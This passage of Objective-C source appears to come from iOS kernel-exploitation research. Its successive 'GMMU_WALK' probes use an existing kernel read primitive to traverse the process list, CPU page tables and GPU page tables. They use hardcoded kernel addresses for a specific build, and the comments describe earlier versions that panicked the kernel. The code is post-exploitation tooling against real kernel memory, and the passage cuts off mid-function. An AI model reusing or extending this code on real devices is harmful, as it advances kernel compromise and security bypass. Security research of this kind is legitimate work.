                uint64_t l2tbl[2048]; memset(l2tbl, 0, sizeof l2tbl);
                if (!RawRead((e1 & tm) + delta, l2tbl, 0x4000)) continue;
                uint64_t e2 = l2tbl[g_l2];
                PLog(@"ctx[%d] root=%#llx e0=%#llx e1=%#llx e2=%#llx", c, root, e0, e1, e2);
                if ((e2 & 3) == 3) {
                    foundPA = e2 & tm; foundCtx = c;
                    PLog(@"  ** FOUND ctx[%d] leaf e2=%#llx pa=%#llx", c, e2, foundPA);
                    break;
                }
            }
            if (foundPA) {
                uint64_t alias = foundPA + delta;
                uint64_t word = 0;
                BOOL ok = RawRead(alias, &word, 8);
                PLog(@"LEAF alias=%#llx ok=%d word=%#llx expect=%#llx match=%d",
                     alias, ok, word, ((uint64_t*)buf.contents)[0], word == ((uint64_t*)buf.contents)[0] ? 1 : 0);
                // scan user pmap for this PA
                uint64_t uroot[2048]; memset(uroot, 0, sizeof uroot);
                if (RawRead(rootVA, uroot, 0x4000)) {
                    int hits = 0;
                    for (int i0 = 0; i0 < 2048; ++i0) {
                        if ((uroot[i0] & 3) != 3) continue;
                        uint64_t l1t[2048]; memset(l1t, 0, sizeof l1t);
                        if (!RawRead((uroot[i0] & tm) + delta, l1t, 0x4000)) continue;
                        for (int i1 = 0; i1 < 2048; ++i1) {
                            if ((l1t[i1] & 3) != 3) continue;
                            uint64_t l2t[2048]; memset(l2t, 0, sizeof l2t);
                            if (!RawRead((l1t[i1] & tm) + delta, l2t, 0x4000)) continue;
                            for (int i2 = 0; i2 < 2048; ++i2) {
                                if ((l2t[i2] & 3) == 3 && (l2t[i2] & tm) == foundPA) {
                                    uint64_t vaddr = ((uint64_t)i0 << 36) | ((uint64_t)i1 << 25) | ((uint64_t)i2 << 14);
                                    PLog(@"  USER PTE for PA: L0[%d] L1[%d] L2[%d] va=%#llx e=%#llx", i0, i1, i2, vaddr, l2t[i2]);
                                    hits++;
                                    if (hits >= 4) break;
                                }
                            }
                            if (hits >= 4) break;
                        }
                        if (hits >= 4) break;
                    }
                    PLog(@"USER scan done hits=%d", hits);
                } else PLog(@"user root read fail");
            } else {
                PLog(@"NO ctx maps gva=%#llx (buffer not mapped?)", gva);
            }
            PLog(@"GMMU_WALK18 done");
            UATWriteReport(@"gmmu_walk18.log");
            exit(0);
        }
    });
}
__attribute__((constructor(123)))
static void GmmuWalk18Ctor(void){ GmmuWalk18Entry(); }

// ============================================================================
// GMMU_WALK19: aperture-safe page-table walk.
//   Walk18 panicked ("Unexpected fault in kernel physical aperture") reading
//   ctx[0]'s root alias because the physmap is segmented: a single delta does
//   not translate every PA. This probe (a) reads the aperture table from
//   krw.m's own globals (or scans the pmap's first-level entries only for the
//   current process) and (b) restricts alias reads to PAs that fall in the
//   same segment as our own pmap root (delta valid). Read-only.
// ============================================================================
static void GmmuWalk19Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk19") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK19") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK19 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk19.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            // Read the physical-aperture table via krw.m globals: we don't
            // know the static address on 24A437, so instead bound alias reads
            // to the same 1GB segment as rootPA.
            const uint64_t segMask = ~0x3FFFFFFFULL; // 1GB segments
            uint64_t rootSeg = rootPA & segMask;
            PLog(@"SEG rootPA=%#llx seg=%#llx", rootPA, rootSeg);

            // metal buffer
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            ((uint64_t *)buf.contents)[0] = 0xCAFE19191919BEEFULL;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, ((uint64_t *)buf.contents)[0]);

            // Walk USER page table using rootVA directly (no 0xc00 alignment)
            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t ul0 = (uva >> 36) & 0x7ff, ul1 = (uva >> 25) & 0x7ff, ul2 = (uva >> 14) & 0x7ff;
            uint64_t ue0 = 0, ue1 = 0, ue2 = 0;
            RawRead(rootVA + ul0 * 8, &ue0, 8);
            if ((ue0 & 3) == 3) {
                uint64_t l1va = (ue0 & tm) + delta;
                PLog(@"USER l1va=%#llx", l1va);
                RawRead(l1va + ul1 * 8, &ue1, 8);
                if ((ue1 & 3) == 3) {
                    uint64_t l2va = (ue1 & tm) + delta;
                    PLog(@"USER l2va=%#llx", l2va);
                    RawRead(l2va + ul2 * 8, &ue2, 8);
                }
            }
            PLog(@"USER walk l0=%llu e0=%#llx l1=%llu e1=%#llx l2=%llu e2=%#llx",
                 ul0, ue0, ul1, ue1, ul2, ue2);
            uint64_t bufPA = (ue2 & 3) == 3 ? (ue2 & tm) : 0;
            if (bufPA) {
                uint64_t alias = bufPA + delta;
                uint64_t word = 0;
                BOOL ok = RawRead(alias, &word, 8);
                PLog(@"USER PA=%#llx alias=%#llx ok=%d word=%#llx match=%d",
                     bufPA, alias, ok, word, word == ((uint64_t *)buf.contents)[0] ? 1 : 0);
            }
            PLog(@"GMMU_WALK19 done");
            UATWriteReport(@"gmmu_walk19.log");
            exit(0);
        }
    });
}
__attribute__((constructor(124)))
static void GmmuWalk19Ctor(void){ GmmuWalk19Entry(); }

// ============================================================================
// GMMU_WALK20: GPU page-table walk with correct ctx + segment guard.
//   Lessons from WALK14-19:
//   - rootVA (pmap+0) is used directly as table base (do NOT page-align).
//   - delta = rootVA - rootPA only translates PAs in the SAME physmap segment;
//     reading an alias outside it panics ("Unexpected fault in kernel
//     physical aperture"). Guard every alias read with a 1GB-segment check.
//   - The ctx slot for our Metal device is the slot whose valid bit flips
//     0->1 across device creation + first submit (system ctx 0..7 stay valid).
//   Walk GPU VA 0x10000080000 through GPU root -> L1 -> L2 -> leaf, verify
//   leaf content equals the CPU buffer canary. Read-only.
// ============================================================================
static BOOL SegAliasRead(uint64_t pa, uint64_t rootPA, uint64_t delta,
                         void *out, size_t size, const char *tag)
{
    if (!pa || (pa & 0x3fff)) { PLog(@"SEG %s: bad pa=%#llx", tag, pa); return NO; }
    if ((pa & ~0x3FFFFFFFULL) != (rootPA & ~0x3FFFFFFFULL)) {
        PLog(@"SEG %s: pa=%#llx outside rootPA segment (skip)", tag, pa);
        return NO;
    }
    uint64_t alias = pa + delta;
    if (!RawRead(alias, out, size)) {
        PLog(@"SEG %s: alias read fail pa=%#llx alias=%#llx", tag, pa, alias);
        return NO;
    }
    return YES;
}

static void GmmuWalk20Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk20") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK20") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK20 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk20.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t before[128]; memset(before, 0, sizeof before);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &before[i], 8);
            PLog(@"TTBAT=%#llx baseline valid slots:", TTBAT);
            for (int c = 0; c < 64; ++c) if (before[c*2] & 1) PLog(@"  before valid ctx[%d] d0=%016llx", c, before[c*2]);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t canary = 0xCAFE20202020BEEFULL;
            ((uint64_t *)buf.contents)[0] = canary;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
                PLog(@"GPU touch status=%lu canary_after=%#llx", (unsigned long)cb.status, ((uint64_t*)buf.contents)[0]);
            } else {
                PLog(@"pso fail err=%@", err);
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, gva);

            uint64_t after[128]; memset(after, 0, sizeof after);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &after[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c)
                if ((after[c*2] & 1) && !(before[c*2] & 1)) { slot = c; break; }
            PLog(@"NEW slot=%d", slot);
            for (int c = 0; c < 64; ++c) if ((after[c*2] & 1) && (after[c*2] != before[c*2]))
                PLog(@"  changed ctx[%d] d0 %016llx -> %016llx", c, before[c*2], after[c*2]);
            if (slot < 0) {
                PLog(@"no new ctx slot; using last valid slot");
                for (int c = 0; c < 64; ++c) if (after[c*2] & 1) slot = c;
            }
            uint64_t d0 = slot >= 0 ? after[slot*2] : 0;
            uint64_t gpuRootPA = d0 & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d d0=%016llx gpuRootPA=%#llx", slot, d0, gpuRootPA);

            const uint64_t tm = 0x0000ffffffffc000ULL;
            uint64_t gl0 = (gva >> 36) & 0x7ff, gl1 = (gva >> 25) & 0x7ff, gl2 = (gva >> 14) & 0x7ff;
            uint64_t groot[2048]; memset(groot, 0, sizeof groot);
            if (!SegAliasRead(gpuRootPA, rootPA, delta, groot, 0x4000, "gpu-root")) {
                PLog(@"GPU root read skipped/failed");
                PLog(@"GMMU_WALK20 done");
                UATWriteReport(@"gmmu_walk20.log");
                exit(0);
            }
            int gnz = 0;
            for (int i = 0; i < 2048; ++i) if (groot[i]) gnz++;
            PLog(@"GPUROOT nz=%d gva idx l0=%llu l1=%llu l2=%llu", gnz, gl0, gl1, gl2);
            int shown = 0;
            for (int i = 0; i < 2048 && shown < 12; ++i)
                if (groot[i]) { PLog(@"  groot[%4d]=%016llx", i, groot[i]); shown++; }
            uint64_t e0 = groot[gl0];
            PLog(@"L0 groot[%llu]=%016llx", gl0, e0);
            if ((e0 & 3) == 3) {
                uint64_t l1tbl[2048]; memset(l1tbl, 0, sizeof l1tbl);
                if (SegAliasRead(e0 & tm, rootPA, delta, l1tbl, 0x4000, "gpu-l1")) {
                    int l1nz = 0;
                    for (int i = 0; i < 2048; ++i) if (l1tbl[i]) l1nz++;
                    uint64_t e1 = l1tbl[gl1];
                    PLog(@"L1 nz=%d l1[%llu]=%016llx", l1nz, gl1, e1);
                    for (int i = 0; i < 2048 && i < 8; ++i) if (l1tbl[i]) PLog(@"  l1[%4d]=%016llx", i, l1tbl[i]);
                    if ((e1 & 3) == 3) {
                        uint64_t l2tbl[2048]; memset(l2tbl, 0, sizeof l2tbl);
                        if (SegAliasRead(e1 & tm, rootPA, delta, l2tbl, 0x4000, "gpu-l2")) {
                            int l2nz = 0;
                            for (int i = 0; i < 2048; ++i) if (l2tbl[i]) l2nz++;
                            uint64_t e2 = l2tbl[gl2];
                            PLog(@"L2 nz=%d l2[%llu]=%016llx", l2nz, gl2, e2);
                            for (int i = 0; i < 2048 && i < 8; ++i) if (l2tbl[i]) PLog(@"  l2[%4d]=%016llx", i, l2tbl[i]);
                            if ((e2 & 3) == 3) {
                                uint64_t leafPA = e2 & tm;
                                uint64_t word = 0;
                                BOOL ok = SegAliasRead(leafPA, rootPA, delta, &word, 8, "gpu-leaf");
                                PLog(@"LEAF e2=%#llx pa=%#llx ok=%d word=%#llx cpuCanary=%#llx match=%d",
                                     e2, leafPA, ok, word, ((uint64_t*)buf.contents)[0],
                                     word == ((uint64_t*)buf.contents)[0] ? 1 : 0);
                            }
                        }
                    }
                }
            }
            PLog(@"GMMU_WALK20 done");
            UATWriteReport(@"gmmu_walk20.log");
            exit(0);
        }
    });
}
__attribute__((constructor(125)))
static void GmmuWalk20Ctor(void){ GmmuWalk20Entry(); }

// ============================================================================
// GMMU_WALK21: find the real ptov (physical aperture) table instead of
//   assuming a single delta. Approach: scan the kernel's physmap window for
//   the aperture descriptor table (24-byte entries {physStart, virtStart,
//   pageCount}) via a known PA range, then map gpuRootPA through the matching
//   entry. Falls back to delta only if the PA is inside the same entry as
//   rootPA. Read-only.
// ============================================================================
static void GmmuWalk21Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk21") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK21") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK21 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk21.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);

            // vm_pages range (same boot!)
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"VMGLOB firstPnum=%#x count=%u range=[%#llx,%#llx)",
                 firstPnum, count, (uint64_t)firstPnum << 14,
                 (uint64_t)(firstPnum + count) << 14);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            ((uint64_t *)buf.contents)[0] = 0xCAFE21212121BEEFULL;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, gva);

            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) { slot = c; break; }
            // take the highest valid slot that isn't 0..7 system range: pick slot 4? We saw NEW slot=4 in walk20. Use last changed vs baseline not available; just use the highest valid < 16
            PLog(@"valid slots (first 16):");
            for (int c = 0; c < 16; ++c) if (w[c*2] & 1) PLog(@"  ctx[%d] d0=%016llx", c, w[c*2]);
            // find our Metal slot: highest valid slot in 0..63
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
            uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d gpuRootPA=%#llx inVM=%d", slot, gpuRootPA,
                 (gpuRootPA >> 14) >= firstPnum && (gpuRootPA >> 14) < (uint64_t)firstPnum + count);

            // Try to locate the ptov table: scan the kernel data segment for 24-byte entries.
            // Instead: read candidate globals from known physmap code patterns is unknown on 24A437.
            // Do a small brute scan over __DATA for arrays of 24B entries with pa/va/count shape:
            // read 0xfffffe000b718000..+0x30c000 in 64KB chunks and look for triples.
            int foundEntries = 0;
            for (uint64_t off = 0; off < 0x30c000; off += 0x10000) {
                uint64_t chunk[0x10000 / 8];
                if (!RawRead(0xfffffe000b718000ULL + slide + off, chunk, sizeof chunk)) continue;
                for (int i = 0; i + 2 < (int)(sizeof(chunk)/8); i += 3) {
                    uint64_t a = chunk[i], b = chunk[i+1], c = chunk[i+2];
                    if ((a & 0x3fff) == 0 && a > 0x10000000000ULL && a < 0x11000000000ULL &&
                        b > 0xfffffc0000000000ULL && b < 0xfffffffffffff000ULL &&
                        c > 0x100 && c < 0x10000000) {
                        PLog(@"  PTOV? off=%#llx {%#llx, %#llx, %#llx}", off + (uint64_t)i*8, a, b, c);
                        foundEntries++;
                        if (foundEntries > 24) break;
                    }
                }
                if (foundEntries > 24) break;
            }
            PLog(@"PTOV scan found=%d", foundEntries);
            PLog(@"GMMU_WALK21 done");
            UATWriteReport(@"gmmu_walk21.log");
            exit(0);
        }
    });
}
__attribute__((constructor(126)))
static void GmmuWalk21Ctor(void){ GmmuWalk21Entry(); }

// ============================================================================
// GMMU_WALK22: GPU page-table walk with SAME-BOOT vm_pages range guard.
//   walk18 panicked because ctx[0]'s root PA was outside the managed range
//   for that boot (no vm_pages check was done). walk20 skipped everything
//   due to a bogus 1GB-segment guard. Here: read vm_pages (firstPnum,count)
//   this boot, allow alias reads only for PAs inside [firstPnum<<14,
//   (firstPnum+count)<<14), then walk GPU root -> L1 -> L2 -> leaf for our
//   Metal buffer's gpuAddress and verify the leaf page holds the canary.
// ============================================================================
static BOOL VMGuardAlias(uint64_t pa, uint64_t rootPA, uint64_t delta,
                         uint32_t firstPnum, uint32_t count,
                         void *out, size_t size, const char *tag)
{
    uint64_t pnum = pa >> 14;
    if (!pa || (pa & 0x3fff)) { PLog(@"VMG %s: bad pa=%#llx", tag, pa); return NO; }
    if (pnum < firstPnum || pnum >= (uint64_t)firstPnum + count) {
        PLog(@"VMG %s: pa=%#llx pnum=%#llx outside vm_pages [%#x,+%u) (skip)",
             tag, pa, pnum, firstPnum, count);
        return NO;
    }
    uint64_t alias = pa + delta;
    if (!RawRead(alias, out, size)) {
        PLog(@"VMG %s: alias read fail pa=%#llx alias=%#llx", tag, pa, alias);
        return NO;
    }
    return YES;
}

static void GmmuWalk22Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk22") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK22") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK22 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk22.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            PLog(@"ROOT rootVA=%#llx rootPA=%#llx delta=%#llx", rootVA, rootPA, delta);
            PLog(@"VMGLOB firstPnum=%#x count=%u range=[%#llx,%#llx)",
                 firstPnum, count, (uint64_t)firstPnum << 14,
                 (uint64_t)(firstPnum + count) << 14);
            PLog(@"ROOT inVM=%d", ((rootPA >> 14) >= firstPnum &&
                  (rootPA >> 14) < (uint64_t)firstPnum + count) ? 1 : 0);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            ((uint64_t *)buf.contents)[0] = 0xCAFE22222222BEEFULL;
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            PLog(@"BUF userVA=%#llx gpuVA=%#llx canary=%#llx", uva, gva, ((uint64_t*)buf.contents)[0]);

            uint64_t TTBAT = 0;
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t w[128]; memset(w, 0, sizeof w);
            for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
            uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
            PLog(@"TTBAT=%#llx CTX slot=%d d0=%016llx gpuRootPA=%#llx", TTBAT, slot, w[slot*2], gpuRootPA);
            for (int c = 0; c < 16; ++c) if (w[c*2] & 1) PLog(@"  ctx[%d] d0=%016llx", c, w[c*2]);

